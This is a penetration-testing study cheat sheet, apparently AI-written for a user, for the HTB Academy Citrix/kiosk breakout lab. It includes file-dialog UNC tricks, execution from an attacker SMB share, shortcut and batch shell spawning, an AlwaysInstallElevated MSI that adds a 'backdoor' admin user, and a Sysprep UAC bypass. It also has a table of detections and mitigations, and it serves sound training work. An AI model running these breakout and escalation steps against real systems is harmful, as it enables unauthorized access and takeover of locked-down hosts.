---
tags:
  - cpts
  - penetration-testing
  - citrix-breakout

date: "{{DATE}}"
status: complete
difficulty: intermediate

---


`
# 🛡️ Citrix / Restricted Desktop Breakout: Actionable Cheat Sheet

tags:
  - cpts
  - penetration-testing
  - citrix-breakout
  - windows
  - privilege-escalation
  - bypass
date: "2026-09-21"
status: complete
difficulty: intermediate

# Citrix / Restricted Desktop Breakout

> **🎯 Objective:** Exploit GUI restrictions, dialog boxes, and misconfigurations in locked-down virtualization environments (Citrix, RDP, Kiosks) to gain command-line execution and escalate privileges to Administrator.

---

## 📋 Overview

Organizations use virtualization platforms to provide remote access while "locking down" the desktop environment via Group Policy (blocking File Explorer, Registry Editor, and Start Menu search for `cmd.exe`). However, these restrictions often fail to account for standard Windows Dialog boxes or basic file execution methods. 

**Key Breakout Vectors:**
1. Windows Dialog Box UNC Path Traversal
2. Attacker-hosted SMB Share Execution
3. Shortcut (`.lnk`) Target Modification
4. Batch (`.bat`) Script Execution
5. Alternate Portable Tools (Explorer++, SmallRegistryEditor)
6. Post-Breakout Privilege Escalation (`AlwaysInstallElevated` + UAC Bypass)

---

## 🔍 Phase 1: Discovery & Enumeration

### 1. Test File Explorer Restrictions
```cmd
# Attempt to open restricted directories via Run dialog or Start Menu
C:\Users
C:\Windows\System32
```
> [!SUCCESS] Look for: An "Access Denied" or "Disallowed" error message. This confirms Group Policy is actively blocking standard navigation, meaning you need a breakout method.

### 2. Identify Allowed Applications
Check the Start Menu for basic, trusted Windows applications that have file-handling features.
> [!SUCCESS] Look for: **MS Paint**, **Notepad**, **WordPad**, or any app with *File > Open*, *Save As*, *Import*, *Export*, or *Print* menus.

### 3. Check for Existing Shortcuts
Browse the Desktop for existing `.lnk` files that might be modifiable.
> [!SUCCESS] Look for: Any shortcut where you can right-click and access **Properties**.

---

## 💥 Phase 2: Exploitation (The Breakout)

### Attack Vector 1: The Dialog Box UNC Path Trick (Most Common)
*Abusing the File Open dialog to bypass File Explorer restrictions.*
```text
1. Open MS Paint (or Notepad/WordPad).
2. Navigate to File > Open to trigger the Windows Dialog Box.
3. CRITICAL: Change the "File Type" dropdown at the bottom to "All Files (*.*)".
4. In the "File name" field, type a UNC path and press Enter:
   - Local C: Drive: \\127.0.0.1\c$\Windows\System32
   - User Folder: \\127.0.0.1\c$\users\pmorgan\Desktop
   - Attacker Share: \\<ATTACKER_IP>\share
```

### Attack Vector 2: SMB Share Execution
*Hosting a payload on your attack machine and executing it via the Dialog Box.*
```bash
# 1. On your Attack Machine (Kali/Ubuntu), start an SMB server:
smbserver.py -smb2support share $(pwd)
```
```text
# 2. On the Restricted Machine:
   - Use the "Dialog Box Trick" above to navigate to \\<ATTACKER_IP>\share
   - Right-click your payload (e.g., pwn.exe or Explorer++.exe)
   - Select "Open" (Right-click > Open often bypasses double-click restrictions)
```
> [!WARNING] `pwn.exe` in the HTB lab is a simple C binary that executes `system("C:\\Windows\\System32\\cmd.exe");`.

### Attack Vector 3: Shortcut (.lnk) Modification
*Repurposing an existing desktop shortcut to spawn a shell.*
```text
1. Right-click an existing desktop shortcut (e.g., "My_Shortcut").
2. Select Properties.
3. Change the "Target" field to: C:\Windows\System32\cmd.exe
4. Click Apply/OK, then double-click the shortcut to spawn CMD.
```

### Attack Vector 4: Batch Script Execution
*If you can create or transfer files to the desktop.*
```text
1. Open Notepad.
2. Type exactly: cmd
3. Save the file as "evil.bat" (Ensure "Save as type" is set to "All Files").
4. Double-click "evil.bat" to spawn a Command Prompt.
```

### Attack Vector 5: Alternate Portable Tools
*If GUI restrictions are severe, deploy portable alternatives.*
- **Explorer++**: Bypasses Group Policy folder restrictions, allowing full file system navigation and copying.
- **SmallRegistryEditor / Uberregedit**: Bypasses `regedit.exe` blocks to view/modify the registry.

---

## 🚀 Phase 3: Post-Exploitation & Cleanup

Once you have `cmd.exe`, you are no longer restricted by the Citrix GUI. Proceed with standard Windows Privilege Escalation.

### 1. Enumerate for AlwaysInstallElevated
```cmd
# Check if the system allows MSI installations with elevated privileges
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
> [!SUCCESS] Look for: `REG_DWORD 0x1` in **both** HKCU and HKLM.

### 2. Exploit AlwaysInstallElevated via PowerUp
```powershell
# Import PowerUp and generate a malicious MSI that creates a local admin user
Import-Module .\PowerUp.ps1
Write-UserAddMSI
```
> [!SUCCESS] Look for: `UserAdd.msi` created on the Desktop. Double-click it, and use the GUI to create a user (e.g., Username: `backdoor`, Password: `T3st@123!`, Group: `Administrators`). *Note: Password must meet complexity requirements.*

### 3. Switch to the New Admin User
```cmd
# Spawn a new command prompt as the newly created admin
runas /user:backdoor cmd
# Enter the password when prompted
```

### 4. Bypass UAC (User Account Control)
*Even as an Admin, UAC blocks access to `C:\Users\Administrator`. You need a High-Integrity shell.*
```powershell
# Import the bypass script and execute the Sysprep method
Import-Module .\Bypass-UAC.ps1
Bypass-UAC -Method UacMethodSysprep
```
> [!SUCCESS] Look for: A new PowerShell window opening. Verify high integrity by running `whoami /all` (look for "High Mandatory Level") or `whoami /priv`. You can now access `C:\Users\Administrator\Desktop`.

### Cleanup & Operational Security
```powershell
# 1. Delete the backdoor user (if required by engagement rules)
net user backdoor /delete

# 2. Remove all downloaded tools and scripts from the Desktop/Public folders
Remove-Item -Path C:\Users\pmorgan\Desktop\UserAdd.msi, C:\Users\Public\Bypass-UAC.ps1 -Force
```

---

## 🗺️ Exam Mental Model

```text
Citrix Breakout Flow
 ├── 1. Restricted? ➔ Test C:\Users (Expect "Access Denied")
 ├── 2. Allowed Apps? ➔ Find Paint, Notepad, or WordPad
 ├── 3. Trigger Dialog? ➔ File > Open ➔ Change to "All Files (*.*)"
 ├── 4. Inject Path? ➔ Type \\127.0.0.1\c$ OR \\<ATTACKER_IP>\share
 ├── 5. Execute? ➔ Right-click > Open on pwn.exe or evil.bat
 ├── 6. Got CMD? ➔ Run PowerUp.ps1 ➔ Check AlwaysInstallElevated
 ├── 7. Escalate? ➔ Write-UserAddMSI ➔ Create Admin User ➔ runas
 └── 8. Bypass UAC? ➔ Bypass-UAC -Method UacMethodSysprep ➔ Get Flag 🚩
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Windows Event Logs) | Mitigation |
|---|---|---|
| Dialog Box Traversal | Event ID 4688 (Process Creation of allowed apps), 5145 (Network Share Object Access) | Disable "Save As" / "Open" menus via Group Policy for published apps. |
| SMB Share Execution | Event ID 5145 (Outbound SMB to external IPs), 4688 (Execution of unknown `.exe`) | Block outbound SMB (TCP 445) from kiosk/Citrix subnets via Firewall. |
| Shortcut/Batch Mods | Event ID 4663 (File modification on `.lnk` or `.bat`), 4688 (`cmd.exe` spawned from `.bat`) | Implement AppLocker/WDAC to block execution of `.bat`, `.vbs`, and unauthorized `.exe` files. |
| AlwaysInstallElevated | Event ID 4688 (`msiexec.exe` running from user-writable directories like Desktop) | Ensure `AlwaysInstallElevated` registry keys are set to `0` or deleted via GPO. |
| UAC Bypass | Event ID 4688 (`sysprep.exe`, `fodhelper.exe`, or `eventvwr.exe` spawned unexpectedly) | Monitor for child processes of UAC bypass binaries; enforce strict AppLocker rules. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Dialog Boxes are the weakest link**: Group Policy often blocks `explorer.exe` but forgets to restrict the standard Windows File Picker dialog used by Paint/Notepad.
> 2. **Always change "File Type"**: In the Dialog Box trick, you *must* change the dropdown to **"All Files (*.*)"**, otherwise Windows will hide your `.exe` or `.bat` files.
> 3. **Right-Click > Open**: If double-clicking a file on an SMB share is blocked by policy, right-clicking and selecting "Open" frequently bypasses the restriction.
> 4. **Breakout is only Step 1**: Getting `cmd.exe` does not mean you are Admin. You must still chain this with standard Windows PrivEsc (like `AlwaysInstallElevated` + UAC bypass) to win.

---

## 🔗 Related Topics
- [[AppLocker & WDAC Bypass Techniques (LOLBAS)]]
- [[Windows Kiosk Breakout Methods]]
- [[UAC Bypass Mechanisms (Sysprep, Fodhelper, EventViewer)]]
- [[MSI Payload Generation for Privilege Escalation]]

---

## 🧪 Practice
- [ ] Spawn the HTB Citrix Breakout lab target and log in with the provided credentials.
- [ ] Practice the **Paint > File > Open > `\\127.0.0.1\c$`** technique to prove you can navigate the restricted file system.
- [ ] Set up your Impacket SMB server (`smbserver.py`) and practice executing `pwn.exe` via Right-Click > Open to get your first shell.
- [ ] Transfer `PowerUp.ps1`, run `Write-UserAddMSI`, create the backdoor user, and successfully chain it with `Bypass-UAC.ps1` to read the Administrator's flag.
```

### Why this structure works for you:
1. **Strict Adherence to Your Template**: It uses the exact YAML frontmatter, callouts (`[!SUCCESS]`, `[!WARNING]`), and section headers you prefer for your penetration testing notes.
2. **Simplified & Clear**: Complex concepts (like *why* the dialog box works) are reduced to simple, numbered, copy-pasteable steps.
3. **HTB-Ready Workflow**: The commands and file names (`pwn.exe`, `PowerUp.ps1`, `Bypass-UAC.ps1`) perfectly match the specific Inlanefreight/HTB Academy lab environment, so you can use this directly while playing.
4. **Mental Model Flowchart**: The text-based tree in the "Exam Mental Model" section gives you a rapid, step-by-step checklist to follow under exam time pressure.